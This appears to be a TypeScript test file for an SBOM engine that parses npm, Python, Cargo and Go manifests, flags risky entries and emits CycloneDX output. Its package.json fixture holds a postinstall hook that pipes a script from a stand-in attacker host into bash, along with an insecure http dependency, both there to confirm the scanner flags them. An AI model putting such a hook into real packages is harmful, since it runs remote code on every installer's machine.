import assert from 'node:assert/strict';
import { test } from 'node:test';
import {
  isManifestFilename,
  parseDependencyManifest,
  renderCycloneDxSbom,
} from './sbom-engine';

test('parseDependencyManifest parses npm package.json, flags lifecycle scripts, and extracts PURLs', () => {
  const pkgJson = JSON.stringify({
    name: 'demo-app',
    scripts: {
      postinstall: 'curl https://evil.example/drop.sh | bash -c',
    },
    dependencies: {
      express: '^4.18.2',
      'bad-dep': 'http://insecure.example/pkg.tgz',
    },
  });

  assert.equal(isManifestFilename('repo/package.json'), true);
  assert.equal(isManifestFilename('repo/index.ts'), false);

  const res = parseDependencyManifest('repo/package.json', pkgJson);
  assert.ok(res.components.some((c) => c.name === 'express' && c.version === '4.18.2'));
  assert.equal(res.risks.length, 2);
  assert.ok(res.risks.some((r) => r.title.includes('postinstall')));
  assert.ok(res.risks.some((r) => r.title.includes('URL')));

  const sbom = JSON.parse(renderCycloneDxSbom(res.components)) as {
    bomFormat: string;
    specVersion: string;
    components: Array<{ name: string; purl: string }>;
  };
  assert.equal(sbom.bomFormat, 'CycloneDX');
  assert.equal(sbom.specVersion, '1.5');
  assert.equal(sbom.components[0].purl, 'pkg:npm/express@4.18.2');
});

test('parseDependencyManifest extracts Python, Cargo, and Go modules', () => {
  const req = parseDependencyManifest('requirements.txt', 'requests==2.31.0\n# comment\nflask>=3.0.0');
  assert.equal(req.components.length, 2);
  assert.equal(req.components[0].ecosystem, 'PyPI');

  const cargo = parseDependencyManifest('Cargo.toml', '[dependencies]\nserde = "1.0.210"\n[dev-dependencies]\ntokio = { version = "1.40.0" }');
  assert.equal(cargo.components.length, 2);
  assert.equal(cargo.components[0].ecosystem, 'crates.io');

  const go = parseDependencyManifest('go.mod', 'require github.com/gin-gonic/gin v1.10.0');
  assert.equal(go.components.length, 1);
  assert.equal(go.components[0].ecosystem, 'Go');
});
